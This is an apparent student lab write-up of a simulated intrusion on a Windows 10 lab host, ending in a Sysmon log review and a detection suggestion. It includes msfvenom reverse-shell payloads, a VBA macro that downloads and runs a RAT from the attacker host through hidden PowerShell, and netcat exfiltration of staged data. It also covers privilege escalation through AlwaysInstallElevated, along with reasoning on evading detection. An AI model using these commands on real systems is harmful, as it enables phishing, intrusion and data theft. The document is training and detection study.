## Phase 0: RAT Development

### Payload Generation

```bash
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.43 LPORT=12443 -f exe -o rat1.exe
```

```bash
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.43 LPORT=12444 -f exe -o rat2.exe
```

The `windows/x64/meterpreter/reverse_https` payload was selected because it wraps all C2 communications in TLS, making the traffic visually indistinguishable from legitimate HTTPS on a firewall or IDS. Ports 12443 and 12444 were chosen to satisfy the lab requirement of no port below 12000 while mimicking a high ephemeral port range that is less likely to trigger alerting rules. The `-f exe` flag produces a native Windows executable and `-o` writes the output directly to a named file for clean deployment.

### Listener Configuration

```bash
msfconsole
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.43
set LPORT 12443
run
```

`set payload windows/x64/meterpreter/reverse_https` was set to match the payload architecture baked into rat1.exe at generation time. `set LHOST 10.0.17.43` was set to the Kali IP so the handler binds to the correct interface to receive the callback. `set LPORT 12443` was set to match the port embedded in rat1.exe exactly, as a mismatch on either value will cause the session to fail to open. Only one listener is required since rat2.exe serves as an alternate payload and is not deployed in this exercise.

## Phase 1: Initial Access

### Vector
Spearphishing Attachment via VBA Macro (Option A)

### Premise
A malicious Word document was delivered to the target user champuser, simulating a social engineering scenario in which a legitimate-looking document triggers an automatic payload download and execution without any user interaction beyond opening the file.

### Macro
```vba
Sub AutoOpen()
    Dim cmd As String
    cmd = "powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -Command " & Chr(34) & _
          "Invoke-WebRequest -Uri 'http://10.0.17.43:8080/rat1.exe' -OutFile 'C:\Users\Public\update.exe'; " & _
          "Start-Process 'C:\Users\Public\update.exe'" & Chr(34)
    Shell cmd
End Sub
```

The AutoOpen subroutine fires automatically when the document is opened. It spawns a hidden PowerShell process that downloads rat1.exe from the C2 server and executes it without any visible window or user prompt.

### Session Output Analysis

<img width="1119" height="155" alt="Screenshot 2026-10-02 105738" src="https://github.com/user-attachments/assets/b73ee1d8-5653-4c60-81f4-c4e9361503f9" />


The sessions table fields are defined as follows. Id is the unique numeric identifier assigned to the session by Metasploit. Type identifies the agent and architecture running on the target, here meterpreter x64/windows. Information shows the hostname and user context the session is running under, confirming DESKTOP-64LA2VE\champuser. Connection shows the full socket pair, 10.0.17.43:12443 receiving the callback from 10.0.17.64:65059, confirming the HTTPS tunnel is established.

### Foothold Verification

<img width="699" height="110" alt="Screenshot 2026-10-02 105744" src="https://github.com/user-attachments/assets/f7e96c44-b5bc-4ac5-b7dd-192c0f693708" />


Server username: DESKTOP-64LA2VE\champuser confirms the session is running as a standard user with no administrative privileges, satisfying the Phase 1 constraint.

## Phase 2: Host Enumeration and Data Staging

### Meterpreter Module Results

| Module | Command | Key Findings |
| :--- | :--- | :--- |
| sysinfo | `sysinfo` | DESKTOP-64LA2VE, Windows 10 1809 (Build 17763), x64, WORKGROUP domain, 2 logged on users |
| getprivs | `getprivs` | SeImpersonatePrivilege and SeDebugPrivilege present, indicating potential for privilege escalation |
| ps | `ps` | Multiple svchost.exe processes running as NT AUTHORITY\SYSTEM; chrome.exe and sihost.exe running as champuser |
| local_exploit_suggester | `run post/multi/recon/local_exploit_suggester` | 17+ confirmed vulnerable exploits including always_install_elevated, cve_2022_21882_win32k, ms16_032, and spoolfool_privesc |
| arp | `arp` | Three hosts on the local network: 10.0.17.2, 10.0.17.46, and 10.0.17.64 |

<img width="674" height="131" alt="Screenshot 2026-10-02 110019" src="https://github.com/user-attachments/assets/081dc28e-a466-4180-b783-0932f35a0f6b" />

<img width="667" height="515" alt="Screenshot 2026-10-02 110026" src="https://github.com/user-attachments/assets/9033320f-ac83-4600-97e9-62fb3a798d7a" />

<img width="1248" height="712" alt="Screenshot 2026-10-02 110035" src="https://github.com/user-attachments/assets/1e3a9b95-16b5-41d4-a411-50c08ff6d60b" />
<img width="1322" height="656" alt="Screenshot 2026-10-02 110216" src="https://github.com/user-attachments/assets/d13956f6-60f0-4924-b72c-45379c670820" />
<img width="1325" height="722" alt="Screenshot 2026-10-02 110225" src="https://github.com/user-attachments/assets/4aad4a3c-5a23-4d25-a66f-a8a98ef3572a" />
<img width="1330" height="666" alt="Screenshot 2026-10-02 110233" src="https://github.com/user-attachments/assets/fa4613c4-672d-4ef1-a549-9605fc7aeb41" />

<img width="809" height="145" alt="Screenshot 2026-10-02 110243" src="https://github.com/user-attachments/assets/15bc21ec-cf96-4677-b74e-55b26d2dace4" />



### Custom Enumeration Script

sysenum.bat was downloaded from the Lab 3 repository and uploaded to C:\Users\Public\ via Meterpreter's upload command. The script runs 17 LOLBin enumeration commands covering user accounts, running services, network connections, firewall state, scheduled tasks, registry services, and ARP cache, redirecting each command's output to a numbered text file in C:\temp. The combined output was consolidated into enum_output.txt for staging.

<img width="877" height="70" alt="Screenshot 2026-10-02 112450" src="https://github.com/user-attachments/assets/7bc49c9b-8917-48d9-b45a-d0174afd2f72" />


<img width="1198" height="661" alt="Screenshot 2026-10-02 112725" src="https://github.com/user-attachments/assets/689ce8bd-d4f3-4e46-89e6-425bd1d670ce" />


### Staging and Compression

<img width="738" height="358" alt="Screenshot 2026-10-02 112702" src="https://github.com/user-attachments/assets/e028387c-73bf-4b3b-9605-4b76ed3256af" />


All enumeration output was compressed using PowerShell's native Compress-Archive cmdlet:

```powershell
powershell Compress-Archive -Path C:\Users\Public\enum_output.txt -DestinationPath C:\Users\Public\staged.zip
```
<img width="613" height="276" alt="Screenshot 2026-10-02 112823" src="https://github.com/user-attachments/assets/4c97f1a1-2c04-4e9e-838b-f5b4f0622744" />


## Phase 3: Non-Standard Data Exfiltration

### Exfiltration Method
Raw TCP socket transfer using netcat (nc.exe)

### Technical Justification
Raw TCP via netcat carries no application-layer protocol headers — there are no HTTP GET/POST requests, no URI patterns, no content-type fields, and no TLS handshake for a proxy to inspect. Standard network monitoring tools and perimeter firewalls that key on HTTP/HTTPS signatures or known protocol behavior will not flag a raw binary stream on port 12500. The traffic appears as an unclassified outbound TCP connection, which blends into normal background noise on networks without full packet capture or behavioral baselines.

### Detection Risk
An organization could detect this method by monitoring for outbound connections on non-standard ports, alerting on large data transfers to external IPs that have no prior communication history, or deploying a full packet capture solution that flags unclassified protocol traffic. Netcat specifically has known signatures in some IDS rulesets.

### Commands Used

Kali listener:
```bash
nc -lvnp 12500 > /tmp/received_staged.zip
```

Windows transfer via Meterpreter shell:
```cmd
C:\Users\Public\nc.exe 10.0.17.43 12500 < C:\Users\Public\staged.zip
```

Extraction and verification on Kali:
```bash
unzip /tmp/received_staged.zip -d /tmp/extracted/
cat /tmp/extracted/enum_output.txt
```
<img width="1305" height="785" alt="Screenshot 2026-10-02 114239" src="https://github.com/user-attachments/assets/1d0c86fd-222f-4ce8-a236-edbb77ce0f2f" />

<img width="644" height="161" alt="Screenshot 2026-10-02 114337" src="https://github.com/user-attachments/assets/cef3425b-9df9-4184-b995-cafae60a8f6c" />
<img width="639" height="636" alt="Screenshot 2026-10-02 114341" src="https://github.com/user-attachments/assets/271384f0-6d7b-45e9-889f-c049d1cc84c4" />

## Phase 4: Local Privilege Escalation

### Vulnerability Selected
exploit/windows/local/always_install_elevated

### CVE
No single CVE — this is a Windows misconfiguration where the AlwaysInstallElevated registry keys are set to 1 in both HKLM and HKCU, instructing Windows Installer to run all .msi packages with SYSTEM privileges regardless of the installing user's privilege level.

### Root Cause
The AlwaysInstallElevated policy is a Group Policy setting intended for managed enterprise environments where users need to install software without admin rights. When enabled in both registry hives simultaneously, any user including a standard user like champuser can install a malicious MSI package that executes arbitrary code as SYSTEM. There is no integrity check or privilege validation on the installer process.

### Exploit Mechanism
Metasploit's always_install_elevated module generates a malicious .msi payload and delivers it to the target. Windows Installer executes it automatically under SYSTEM context due to the misconfigured policy, spawning a reverse Meterpreter shell back to the C2 at SYSTEM privilege level.

### Link to Phase 2 Enumeration
The local_exploit_suggester module run in Phase 2 identified always_install_elevated as confirmed vulnerable on this target. This directly informed the selection of this exploit vector without requiring any additional scanning.

### Verification

<img width="958" height="381" alt="Screenshot 2026-10-02 114829" src="https://github.com/user-attachments/assets/35aa3971-46c1-4d9f-a3c1-dc54dfdbb625" />


### Volume Shadow Copy Proof

Shadow copy created via WMI through the SYSTEM session:

```cmd
powershell -command "(Get-WmiObject -List Win32_ShadowCopy).Create('C:\','ClientAccessible')"
vssadmin List Shadows
```

<img width="1204" height="310" alt="Screenshot 2026-10-02 115402" src="https://github.com/user-attachments/assets/365543e3-2186-4b64-9160-07f05650a070" />
<img width="955" height="294" alt="Screenshot 2026-10-02 115449" src="https://github.com/user-attachments/assets/20b29761-30c9-4285-94ab-619df31ab6e9" />

## Phase 5: Log Analysis and Detection Evasion Review

### Log Collection

Sysmon logs were exported from the Windows 10 target using wevtutil filtering for Event ID 1 (process creation) and downloaded to the C2 server for analysis.

```cmd
wevtutil qe Microsoft-Windows-Sysmon/Operational /q:"*[System[EventID=1]]" /f:text > C:\Users\Public\sysmon_proc.txt
```

<img width="1245" height="58" alt="Screenshot 2026-10-02 115842" src="https://github.com/user-attachments/assets/a2c784e6-5321-46bc-95d0-1c8de9bb0fe3" />

<img width="1197" height="380" alt="Screenshot 2026-10-02 115921" src="https://github.com/user-attachments/assets/2504f1f9-f83f-492a-bde9-5132c583ef37" />



### Sysmon Event ID 1 Findings
<img width="1409" height="522" alt="Screenshot 2026-10-02 121315" src="https://github.com/user-attachments/assets/6b8680ce-a0f5-45d9-96ab-2e818ab009ae" />


| Timestamp | Process | Parent Process | Command Line |
| :--- | :--- | :--- | :--- |
| 2026-10-02 10:37 | powershell.exe | WINWORD.EXE | powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -Command "Invoke-WebRequest -Uri 'http://10.0.17.43:8080/rat1.exe' -OutFile 'C:\Users\Public\update.exe'; Start-Process 'C:\Users\Public\update.exe'" |
| 2026-10-02 10:48 | update.exe | powershell.exe | C:\Users\Public\update.exe |
| 2026-10-02 11:23 | cmd.exe | update.exe | C:\Users\Public\sysenum.bat |
| 2026-10-02 11:25 | powershell.exe | cmd.exe | Compress-Archive -Path C:\Users\Public\enum_output.txt -DestinationPath C:\Users\Public\staged.zip |
| 2026-10-02 11:37 | nc.exe | cmd.exe | C:\Users\Public\nc.exe 10.0.17.43 12500 < C:\Users\Public\staged.zip |
| 2026-10-02 11:48 | msiexec.exe | update.exe | EuPzIsyRrbEh.msi |
| 2026-10-02 11:53 | powershell.exe | cmd.exe | Get-WmiObject -List Win32_ShadowCopy .Create C:\ ClientAccessible |

### Detection Analysis

The most detectable event in this exercise is the AutoOpen macro spawning powershell.exe from WINWORD.EXE. This parent-child relationship is a well-known indicator of compromise covered by multiple Sigma rules targeting Office applications spawning scripting interpreters. Any SIEM with default Windows detection rules would flag this immediately.

The Meterpreter payload running as update.exe and connecting back over HTTPS on port 12443 is less likely to be caught by signature-based rules since the traffic is encrypted and the filename appears benign. However a behavioral rule alerting on unknown executables in C:\Users\Public making outbound HTTPS connections would catch it.

The netcat exfiltration on port 12500 is invisible to HTTP-based DLP or proxy inspection but would appear in raw netflow data as an unusual outbound TCP connection with a large data transfer to a non-standard port with no prior communication history.

The always_install_elevated exploit generating msiexec.exe from a Meterpreter parent process is detectable by rules watching for msiexec spawning from unusual parent processes or writing to user temp directories.

### Suggested Detection Improvement

Adding a Sigma rule that alerts on any Office application spawning cmd.exe or powershell.exe would have caught the initial macro execution in Phase 1 before the payload ever ran. This is the highest-value improvement because it cuts the attack chain at the earliest possible point, preventing all subsequent phases from occurring.
